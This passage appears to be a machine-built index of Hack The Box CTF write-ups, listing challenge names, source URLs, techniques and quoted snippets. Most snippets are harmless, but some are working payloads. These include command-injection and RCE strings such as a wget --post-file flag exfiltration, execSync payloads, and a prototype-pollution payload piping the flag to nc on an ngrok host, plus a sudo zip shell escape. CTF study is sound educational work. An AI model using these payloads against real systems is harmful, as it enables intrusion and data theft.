  - `function allows us to execute Python code with`
  - `file is obtaining Remote Code Execution using a different payload.`

## baby nginxatsu
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-nginxatsu/
- Techniques indexées : Nginx Misconfiguration, LFI
  - `We have the password hash for user`
  - `, which seems to be the administrator. If we enter the hash in`

## baby ninja jinja
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-ninja-jinja/
  - `As it is using Flask as web framework and Jinja2 as template engine, the vulnerability is related to Server-Side Template Injection (SSTI).`
  - `The server is filtering some characters to try to prevent SSTI, so these characters cannot be used in the payload:`
  - `So we can enter strings in our payload using more URL query parameters, and we avoid using`
  - `key, so we can add it using SSTI and show the controlled input:`
  - `Additionally, I wrote a Python script to automate the command execution and filtering:`

## baby quick maffs
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/quick-maffs/
  - `We can use Python / SageMath for this:`

## Baby RE
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/baby-re/
  - `Use a debugger like GDB and check the expected value of the key.`

## baby todo or not todo
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-todo-or-not-todo/
- Techniques indexées : IDOR, API Abuse
  - `We are also provided with the source code, which is a Flask application (Python). This is`
  - `So, we will exploit a Broken Access Control vulnerability going to`

## baby WAFfles order
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-waffles-order/
  - `XXE exploitation`

## baby website rick
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-website-rick/
- Techniques indexées : Source Code Analysis, Cookies
  - `Since the application is built with Python, it is likely that it uses Flask. Therefore, let’s try to exploit a Server-Side Template Injection (SSTI):`
  - `And this looks like a serialized object. In Python, the typical way to serialize objects is with`
  - `to deserialize the cookie. It is well-known that`
  - `If we set the above cookie, we gain the power to execute Python code with`
  - `This looks like a Python class:`
  - `Moreover, we have a cookie named`
  - `This looks like a Base64-encoded string:`
  - `>>> from base64 import b64encode as b64e, b64decode as b64d`

## Bank-er-smith
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/bank-er-smith/
  - `Python implementation`
  - `We got the Python source code of the server:`
  - `We can do the same in Python, importing SageMath’s functions:`

## Bashic Calculator
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/bashic-calculator/
  - `). Moreover, to bypass that we cannot enter white spaces, we can use string expansion (`
  - `In a first attempt, I tried to leak the contents of the flag via HTTP, using this payload:`
  - `1))<(({wget,--post-file,../challenge/flag.txt,127.0.0.1:80}`
  - `$((1))<(({wget,--post-file,../challenge/flag.txt,127.0.0.1:80}))`
  - `Operation: 1))<(({wget,--post-file,../challenge/flag.txt,127.0.0.1:80}`
  - `Ncat: Version 7.92 ( https://nmap.org/ncat )`
  - `User-Agent: Wget/1.21.3`
  - `But we can come up with this simple payload:`

## BatchCraft Potions
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/batchcraft-potions/
  - `URLs. For that, I reused the Python script to send the request using the verified JWT token:`
  - `Basically, it uses JWT to manage user authentication. If the token is not verified, we are only allowed to access`
  - `to perform the attack and get the verified JWT token. This is the relevant part:`
  - `This is the final payload that will make the bot send back its cookie:`
  - `And there we receive the JWT token and we have the flag:`
  - `Exploit development`
  - `'cookie-parser'`
  - `Everything looks correct since the queries are using prepared statements, so SQL injection is not possible.`

## BBGun06
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/bbgun06/
  - `Using the following Python sentence, we can see what is the payload that is being signed:`
  - `We are given a Python source code that asks for a signature. This is the`

## BFD56
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/bfd56/
  - `We are given the Python source code to encrypt the flag:`

## Biased Heritage
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/biased-heritage/
  - `Python implementation`
  - `. We are provided with the server source code in Python:`
  - `#!/usr/bin/env python3`
  - `is a hash function and`
  - `uses SHA256 as hash function`
  - `. Before going on with the solution, notice that the hash function actually outputs two times the digest:`

## binary basis
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/binary-basis/
  - `We are given the Python source code to encrypt the flag:`

## BinCrypt Breaker
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/bincrypt-breaker/
  - `from pwn import xor`

## BitsNBytes
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/bitsnbytes/
- Techniques indexées : Binary Analysis, Image Comparison
  - `#!/usr/bin/env python3`
  - `And we get a string that seems to be encoded in Base64. And there’s the flag:`

## BitsNBytes
- Source : `hallenges/README.md` — https://forum.hackthebox.com/t/stego-challenge-bitsnbytes-write-up-by-alamot/1636
- Techniques indexées : Image Comparison, ImageMagick

## Blessed
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/blessed/
  - `This challenge was made by me for Hack The Box. We are given the Python source of the server that contains the flag:`

## BlinkerFluids
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/blinkerfluids/
- Techniques indexées : HTML Injection, RCE via PDF
  - `--js\n((require("child_process")).execSync("id > /tmp/RCE.txt"))\n---RCE`
  - `). We only need to use this payload:`
  - `'{"markdown_content":"---js\n((require(\"child_process\")).execSync(\"cat /flag.txt > /app/static/images/flag.txt\"))\n---RCE"}'`

## Bloom Bloom
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/bloom-bloom/
  - `We are given the Python source code that encrypts the flag:`
  - `In this function, the message is encrypted with AES, and the key is the SHA256 hash of`
  - `So, in the end we have encrypted messages with an AES key that is either the SHA256 hash of`
  - `#!/usr/bin/env python3`

## Brainy's Cipher
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/brainys-cipher/
  - `, so let’s do the math in Python:`

## Branching Tactics
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/branching-tactics/

## Breaking Bank
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/breaking-bank/
- Techniques indexées : JWT Exploitation, Race Condition
  - `header and tries to verify it. On success, the email is extracted from the JWT token payload and saved in`
  - `This middleware takes a JWT token from the`
  - `The JWT token verification function is this one. It is a bit long, but not very hard to understand:`
  - `The JWT token header must include`
  - `in order to verify the JWT token.`
  - `’s session. For this, we need to forge a valid JWT token. When JWKS is used, normally we need to modify the`
  - `At this point, we can see the JWT token at`
  - `Next, we need to forge a JWT token as`

## brevi moduli
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/brevi-moduli/
  - `We are given the Python source code of the server:`
  - `#!/usr/bin/env python3`

## CandyVault
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/candyvault/
  - `are strings. So, we can enter objects and thus alter the MongoDB query. As a result, we can even bypass authentication with a payload like this:`
  - `are not empty, so the query will return some result and we will bypass authentication. For more information about this, check NoSQL injection in`
  - `We also have the Python source code of the server (Flask).`
  - `We simply need to use the above payload as`

## Canvas
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/canvas/

## CDNio
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/cdnio/
- Techniques indexées : CDN Bypass, Cache Poisoning
  - `"Invalid token payload!"`
  - `Notice that we need to be authenticated (which is handled by JWT tokens). The response will be our user information (`
  - `{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ4IiwiaWF0IjoxNzQ1ODczMzMxLCJleHAiOjE3NDU5NTk3MzF9.gjhkchVoFMTYWNVoF8LTcKrYYKFVX_tWqEdqqpmt2ro"}`

## Chainsmoker
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/chainsmoker/
  - `This fact encourages to test some payloads for Server-Side Template Injection (SSTI), because usually SSTI appears in challenges related to Flask. For instance, we can send`
  - `At this point, we can inject Python code in order to get Remote Code Execution (RCE). In`
  - `SSTI exploitation`
  - `We are given a Python script called`
  - `that is intended to interact with the remote instance. Moreover, we have some Python source code that are related to Blockchain and might be running in the server.`
  - `: Werkzeug/2.1.2 Python/3.8.10`
  - `with Burp Suite:`
  - `Now we get the request in Burp Suite:`

## ChromeMiner
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/chromeminer/
  - `If we analyze printable strings, we will see that the executable is compiled from C# .NET:`
  - `If we format it a bit, we will see that there are two large arrays of strings called`
  - `. Then, there are a lot of references to strings of`

## Classic, yet complicated!
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/classic-yet-complicated/
- Techniques indexées : Classic, yet complicated!

## Clutch
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/clutch/
  - `We are given the following Python code that implements a quantum algorithm for key distribution:`
  - `# Python implementation of the Frame-based QKD pro`
  - `that presents the quantum algorithm that is implemented in Python. We will be analyzing the algorithm and the code.`
  - `Bob computes sifting strings (sifting bits and measured bits) and sends them to Alice`
  - `Alice performs error detection and correction on Bob’s sifting strings:`
  - `in the Python REPL, with a small key size:`
  - `It looks correct, all sifting strings that start with`
  - `This is very interesting. All used sifting strings are either`

## Colliding Heritage
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/colliding-heritage/
  - `is the output of an MD5 hash, which is known to have collisions. I did a ton of research on ways to compromise this hash function and found`
  - `we can find two slightly different hexadecimal strings that result in the same MD5 hash:`
  - `What costed me a lot to figure out is that appending the same block to the above hexadecimal strings will still produce the same MD5 hash:`
  - `Python implementation`
  - `We are provided with the server source code in Python:`
  - `#!/usr/bin/env python3`
  - `is a hash function and`
  - `uses MD5 as hash function`

## Composition
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/composition/
  - `We are given the source code of the server in Python:`

## Compressor
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/compressor/
  - `sudo zip $TF /etc/hosts -T -TT 'sh #'`
  - `sudo install -m =xs $(which zip) .`

## Computational Recruiting
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/computational-recruiting/
  - `Note: The round() function here is Python 3's round(), which uses a concept called Banker's Rounding`
  - `Also, we are told to use Python because of the built-in`

## Confidentiality
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/blockchain/confidentiality/
- Techniques indexées : ERC-721, ECDSA Signature Malleability
  - `and hash function`

## Converging Visions
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/converging-visions/
  - `We are provided with the server source code in Python:`
  - `This is the implementation in Python:`

## Copperbox
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/copperbox/
  - `We are given the following Python source code that encrypts the flag:`

## CryptoConundrum
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/cryptoconundrum/
  - `Python implementation`
  - `We are given the source code in Python to encrypt a message:`
  - `) as a Python`

## CryptOfTheUndead
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/cryptoftheundead/
  - `or use Python to decrypt the`

## Cryptohorrific: Hack The Box Challenge Writeup
- Source : `hallenges/README.md` — https://medium.com/@sanketkumkar77/cryptohorrific-hack-the-box-challenge-writeup-857caf1def0f
  - `Tools: Burp Suite for web traffic analysis and Ghidra for reverse engineering.`
  - `Step 4: Payload Crafting and Exploitation`
  - `Payload Example`
  - `Key Reuse Exploit:`
  - `Input Validation: Ensure all inputs are validated and sanitized to prevent injection attacks.`

## CurlAsAService
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/curlasaservice/
- Techniques indexées : SSRF, curl Exploitation
  - `Parameter injection`
  - `"curl --proto =http,https -sSL "`
  - `command. We won’t be able to perform a command injection because of`

## Curse Breaker
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/curse-breaker/

## Cursed Secret Party
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/cursed-secret-party/
- Techniques indexées : Stored XSS, CSP Bypass
  - `bot that sets a JWT token with the flag as a cookie and then navigates to`
  - `If we decode the middle part of the JWT token (the payload part), we will get the flag:`
  - `This line of code is vulnerable to HTML injection:`
  - `to use it and load it as a script in the name field (recall HTML injection).`

## Da Vinci
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/da-vinci/
  - `. This looks like an MD5 hash, so let’s put it in`
  - `). If we check the printable strings of`
  - `. We can find a URL in the printable strings of the file:`
  - `And we get a string that seems to be encoded in Base64 (actually, multiple times). And there’s the flag:`

## Deadly Arthropod
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/deadly-arthropod/
  - `. I took inspiration of one of these projects and built my own parser in Python. My code takes the USB events from`

## Debugging Interface challenge hack the box walk-through
- Source : `hallenges/README.md` — https://justus-njogu.medium.com/debugging-interface-challenge-hack-the-box-walk-through-e529c467d3da
- Techniques indexées : UART Debugging, Serial Comms
  - `I used the strings command to see what stings were in the binary file using the command`
  - `strings digital-0.bin`
  - `chmod u+x Logic-2.4.14-linux-x64.AppImage`

## Deterministic
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/deterministic/

## Didactic Octo Paddles
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/didactic-octo-paddles/
- Techniques indexées : JWT None Algorithm, SSTI
  - `Since the token secret is random, we cannot forge any JWT token. Therefore, we must trick the server so that it verifies a malicious JWT token to get access to the application.`
  - `The server is using JSON Web Token (JWT) as authentication method. However, it behaves differently depending on the signing method (it varies between`
  - `Moreover, the data contained in the JWT token is just the user ID, as shown in the`
  - `So, let’s try to forge a JWT token using`
  - `algorithm does not implement any signature, we can modify any field in the JWT token:`
  - `As can be seen, we modified the first part of the JWT token so that the algorithm is`
  - `Let’s set the token as a cookie:`
  - `). As it is shown, we can transform this Server-Side Template Injection (SSTI) in`

## Digital Safety Annex
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/digital-safety-annex/
  - `We are given the Python source code of the server, separated into several files:`
  - `"To prove it, I'm going to upload my most precious`
  - `e super secure SHA-256. No way you can bypass our`
  - `is hash function such as SHA256, and`
  - `and the message hash`

## Diogenes' Rage
- Source : `hallenges/README.md` — https://maddevs.io/writeups/hackthebox-diogenes-rage/
- Techniques indexées : Race Condition, Coupon Abuse

## Distract and Destroy
- Source : `hallenges/README.md` — https://github.com/KanakSasak/HTB-Blockchain

## Down the Rabinhole
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/down-the-rabinhole/
  - `We are given a Python code to encrypt the flag, and the corresponding`
  - `So we have everything, we only need to script it. This is a Python script that solves the challenge:`

## Downgrade
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/downgrade/
  - `├── Microsoft-Windows-SMBClient%4Operational.evtx`
  - `├── Microsoft-Windows-SmbClient%4Connectivity.evtx`
  - `├── Microsoft-Windows-SmbClient%4Security.evtx`

## Dream Diary: Chapter 3
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/dream-diary-chapter-3/
- Techniques indexées : tcache Poisoning, Heap Feng Shui
  - `] running in new terminal: ['/usr/bin/gdb', '-q', './diary3', '3602279', '-x', '/tmp/pwn0e8inigl.gdb']`
  - `] running in new terminal: ['/usr/bin/gdb', '-q', './diary3', '3625301', '-x', '/tmp/pwng9cpqogc.gdb']`
  - `] running in new terminal: ['/usr/bin/gdb', '-q', './diary3', '3631968', '-x', '/tmp/pwn7rw3qc5_.gdb']`
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `Exploit strategy`
  - `There are other ways to bypass`
  - `. As a result, we will be performing a kind of Unsafe Unlink exploit, which will provide overlaping chunks and thus we will be able to perform Tcache poisoning to target`
  - `With the following code, we will have the base address of Glibc and the heap (GDB might be needed to find correct offsets):`

## E.Tree
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/e.tree/
  - `to exploit XPATH injection. We can do a simple check:`
  - `We are also given the source code of the project in Python (Flask).`
  - `) and uses XPATH to query some information. In fact, we can see that the flag is at the bottom of the XML document (separated in two strings):`
  - `The issue here is that it concatenates our input inside the XPATH query. Therefore, this results in an XPATH injection vulnerability. We can find some payloads in`

## Easy Phish
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/osint/easy-phish/
- Techniques indexées : DNS, SPF/DMARC Records

## Eat the Cake!
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/eat-the-cake/
  - `UPX 4.0.2 Markus Oberhumer, Laszlo Molnar & John Reiser Jan 30th 2023`

## Ebola Virus
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/ebola-virus/
  - `Let’s automate the process with Python to get the flag:`
  - `#!/usr/bin/env python3`

## ElElGamal
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/elelgamal/
  - `echo -n 'docker pause `docker ps ' >> /opt/f.sh`
  - `We got the Python source code of the agent (`
  - `the payload is like`
  - `>>> from pwn import b64d`
  - `Now, let’s use a Python script to decrypt all the above values, using the first one to find`
  - `#!/usr/bin/env python3`
  - `docker run --name sosmseww ' >> /opt/f.sh`
  - `kubectl delete ' >> /opt/f.sh`

## Elliptic Labyrinth
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/elliptic-labyrinth/
  - `Python implementation`
  - `We are provided with the server source code in Python:`

## Emdee five for life
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/emdee-five-for-life/
- Techniques indexées : MD5 Hashing, Python Scripting
  - `It seems that we need to compute the MD5 hash of the string and submit it:`
  - `cookie set by the server:`
  - `Once we have a valid script that extracts the string, computes the MD5 hash and sends the POST request, we will obtain the flag:`

## emoji voting
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/emoji-voting/

## Encryption Bot
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/encryption-bot/
  - `Just to verify it, let’s rewrite the above function in Python:`
  - `>>> from pwn import p64`
  - `Here, I found out that the binary is just encoding the bits in a kind of Base64. It is base 64 because it takes 6 bits (`
  - `combinations). But it is not the usual Base64 encoding since the alphabet is a bit different.`

## Eternal Loop
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/eternal-loop/
  - `DoNotTouch: SQLite 3.x database, last written using SQLite version 3021000, page size 1024, file counter 26, database pages 864, cookie 0x22, schema 1, UTF-8, version-valid-for 26`

## ExploitedStream
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/exploitedstream/
  - `which has a Base64-encoded string:`

## ExpressionalRebel
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/expressionalrebel/
- Techniques indexées : Regex ReDoS, Expression Injection
  - `Blacklist bypass`
  - `and perform a Server-Side Request Forgery (SSRF) attack, for example:`
  - `to the code inside the Docker container, and it works. Now we can access`
  - `using a SSRF attack.`
  - `curl 127.0.0.1:1337/api/evaluate -sH`

## Extraterrestrial Persistence
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/extraterrestrial-persistence/
  - `It looks like it is checking some values of the machine, then downloading some payload with`
  - `and executing a Base64-encoded string to save it as a service. Let’s decode the string:`

## Fake News
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/fake-news/
- Techniques indexées : Web Forensics, Source Analysis
  - `Overflow range error (OVERFLOW)`
  - `, we will see a large Base64-encoded payload that is decoded and passed to`
  - `readme.html wp-blog-header.php wp-config-docker.php`

## Fast Carmichael
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/fast-carmichael/
  - `We got the Python source code of the server:`

## Fentastic Moves
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/fentastic-moves/
  - `. For that, we need to understand how FEN works and then program it in Python. I found that`

## Fibopadcci
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/fibopadcci/
  - `We are given the Python source code of the server:`
  - `Now, we will use the following Python script:`
  - `#!/usr/bin env python3`

## Find Marher's Secret
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/find-marhers-secret/
  - `We are given a some Python source code and a server to connect to:`

## Find The Easy Pass
- Source : `hallenges/README.md` — https://www.secjuice.com/htb-find-the-secret-flag-reversing-challenge/
  - `chmod +x secret_flag.bin`
  - `Well, anyway is really simple to bypass, after comparison change the "`

## Flag Command
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/flag-command/
- Techniques indexées : API Exploitation, Command Injection

## FlagCasino
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/flagcasino/

## Fleet Management, Blacksmith, HTB Console, Entity, Leet Test, Format, Bat Computer, Space pirate: Retribution, No Return, Spooky Time, Shooting star, Great Old Talisman
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/great-old-talisman/
- Techniques indexées : Fleet Management, Blacksmith, HTB Console, Entity, Leet Test, Format, Bat Computer, Space pirate: Retribution, No Return, Spooky Time, Shooting star, Great Old Talisman
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `Exploit strategy`
  - `Debugging with GDB`
  - `Let’s start by debugging the program in GDB:`
  - `This is the final exploit:`
  - `#!/usr/bin/env python3`
  - `The full exploit code is here:`

## Flippin Bank
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/flippin-bank/
  - `We are given the Python source code of the server:`
  - `We can translate the above procedure in Python, which is just one XOR operation:`
  - `#!/usr/bin/env python3`

## Forest
- Source : `hallenges/README.md` — https://github.com/z00mik/Stego-Challenges-HackTheBox-Write-Ups
- Techniques indexées : Image Steg, Steghide, Brightness

## Free Services
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/free-services/
  - `olevba 0.60.1 on Python 3.10.9 - http://decalage.info/python/oletools`
  - `Translating to Python`
  - `Therefore, we can mimic the same behavior in Python using this script (replacing`
  - `#!/usr/bin/env python3`

## fs0ciety
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/fs0ciety/
- Techniques indexées : Mr. Robot Themed, File Analysis
  - `Encrypted SSH credentials to access Blume ctOS :`
  - `The large string seems to be encoded in Base64, let’s decode it:`
  - `Now we have binary… Let’s join all the terms and transform it into a hexadecimal number using Python:`

## Full Stack Conf
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/full-stack-conf/

## FullHouse (Lab)
- Source : `hallenges/README.md` — https://www.hackthebox.com/blog/fullhouse-ai-lab
  - `AI Bypass and Exploitation`

## Funds Secured
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/blockchain/funds-secured/

## Gawk
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/hardware/gawk/
- Techniques indexées : Logic Analyzer, SPI Protocol
  - `Starting Nmap 7.93 ( https://nmap.org )`
  - `, which is a tool to interact with printers using PostScript or PJL (printer languages). It works with Python version 2, so let’s use a Docker container:`
  - `Nmap scan report for <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 97.94 seconds`
  - `:/home/rocky -it python:2.7 bash`
  - `You should consider upgrading via the '/usr/local/bin/python -m pip install --upgrade pip' command.`
  - `debug display format id mirror print selftest traversal`

## GhostlyTemplates
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/ghostlytemplates/
- Techniques indexées : Go Template Injection, SSTI
  - `and a Python HTTP server, we will get this result:`
  - `{<IP> curl/8.7.1 {ng-532274-webghostlytemplatesmp-wfngu-9f5b87674-9sgwt`
  - `The above template payload will give us the flag:`

## Golfer - Part 1
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/golfer---part-1/
  - `Nice, all we have to do now is automate the extraction of the flag using the following Python script:`
  - `#!/usr/bin/env python3`

## Gonna-Lift-Em-All
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/gonna-lift-em-all/
  - `We got the Python source code used to encrypt the flag:`
  - `All of the above computations can be done in Python. At the end, we only need to parse`

## Graverobber
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/graverobber/
  - `�?H�� ������o����o���op���o�=6FV(@<REDACTED>GCC: (GNU) 14.2.1 20240805GCC: (GNU) 14.2.1 20240910����=X $�?:W � @s��@�l��@@�� @� ��(@� ��@�`&��@`

## Gunship
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/gunship/
- Techniques indexées : Prototype Pollution, AST Injection
  - `) can lead to Remote Code Execution (RCE) because of a debugging feature. All of this is clearly explained in`
  - `We can test that Prototype Pollution works just by running the challenge in a Docker container and putting a simple`
  - `Now, if we provide the following JSON payload the`
  - `, according to the blogpost mentioned before. With the following payload, we can put some text after a template block (for example`
  - `so we are able to use Prototype Pollution to perform AST Injection and modify the behavior of`
  - `There is a way to gain RCE by using`
  - `This will be the payload to retrieve the flag (using a wildcard):`
  - `'{"artist.name":"Haigh","__proto__.block":{"type":"Text","line":"process.mainModule.require(\"child_process\").execSync(\"cat /app/flag* | nc 0.tcp.ngrok.io 14109\")"}}'`

## Hack The Box Cat Challenge Write-Up
- Source : `hallenges/README.md` — https://danishzia.medium.com/hack-the-box-cat-challenge-write-up-914e0877f68d

## Hack The Box University CTF 2024 Blockchain Challenges Writeup
- Source : `hallenges/README.md` — https://medium.com/@muhammadnafiz2017/hack-the-box-university-ctf-2024-blockchain-challenges-writeup-1787e97f0fff
  - `bytes memory instruction = abi.encodeCall(TARGET_IMPL.upgradeToAndCall, (address(exploit), abi.encodeCall(exploit.initialize, starNames)));`
  - `require(owner != address(0), "FrontierNFT: queried owner for nonexistent token");`
  - `require(_owners[tokenId] != address(0), "FrontierNFT: queried approvals for nonexistent token");`
  - `require(from == ownerOf(tokenId), "FrontierNFT: transfer of token that is not own");`
  - `require(_owners[tokenId] == address(0), "FrontierNFT: token already minted");`
  - `Here is the exploit contract.`
  - `function _prefixed(bytes32 hash) internal pure returns (bytes32) {`
  - `return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", hash));`

## Hack The Box Writeup— Bypass
- Source : `hallenges/README.md` — https://medium.com/swlh/hack-the-boxdwriteup-rev-1-a94282cb0c63
  - `Title: Hack The Box Writeup— Bypass`
  - `… WOOPS! We do not know the correct authentication and yet we can bypass the authentication. Now we are facing the second problem, the secret key.`
  - `If we back to our method 0, after we bypass the first authentication, we call method 2. Let’s take a look at method 2.`

## Hack The Box | Cyber Apocalypse CTF 2025 - OSINT Writeup
- Source : `hallenges/README.md` — https://blog.carsonshaffer.me/hack-the-box-cyber-apocalypse-ctf-2025-osint-writeup-c5ab878b700c
- Techniques indexées : Geolocation, Social Media, Public Records

## Hack The Box — Crypto Challenge: Dynastic Writeup
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-crypto-challenge-dynastic-writeup-0e03ba6cd432
- Techniques indexées : Custom Cipher, Python Scripting
  - `This is a Python script to encrypt the flag.`

## Hack The Box — Forensics: An Unusual Sighting Writeup
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-forensics-an-unusual-sighting-writeup-ba20a80a09db
  - `To connect, use: `nc <ip address> <port>` on Linux.`
  - `Our first question is: What is the IP address and port of the SSH server? (IP:PORT)`
  - `And upon inspecting the first few lines in the SSH logs file, we find it:`
  - `This is what the bash history says, which corresponds to the ssh logs as the attacker logged out shortly after executing this.`
  - `There we go! Overall, it was a very easy challenge, the only prerequisite is to be able to review ssh logs and bash history correctly.`

## Hack The Box — Forensics: Phreaky Writeup
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-forensics-phreaky-writeup-9fde5c245f75
- Techniques indexées : PCAP Analysis, Data Extraction
  - `echo <"base64 string here"> | base64 -d > <challenge_filename.zip> unzip -P <password> <your file name.zip>`
  - `Now we know that it’s encoded in base64, and we will likely need to decode that. Let’s see more.`
  - `The last block is the important bit. That’s the base64 encoding, which we will need to decode. To do that, we can run the following command in a shell:`

## Hack The Box — Hardware Challenge: Debug Writeup
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-hardware-challenge-debug-writeup-3889089897ef
  - `Now, after installing it, we can upload our SAL file to the analyzer. This is how our serial signal looks:`

## Hack The Box — Pwn Challenge: Getting Started
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-pwn-challenge-getting-started-54acc706afa7
  - `Overall, it was a very easy challenge which was intended to demonstrate the basic concept of a stack buffer overflow. See you for the next pwn challenge!`
  - `Title: Hack The Box — Pwn Challenge: Getting Started`
  - `URL Source: https://medium.com/@rahulhoysala07/hack-the-box-pwn-challenge-getting-started-54acc706afa7`
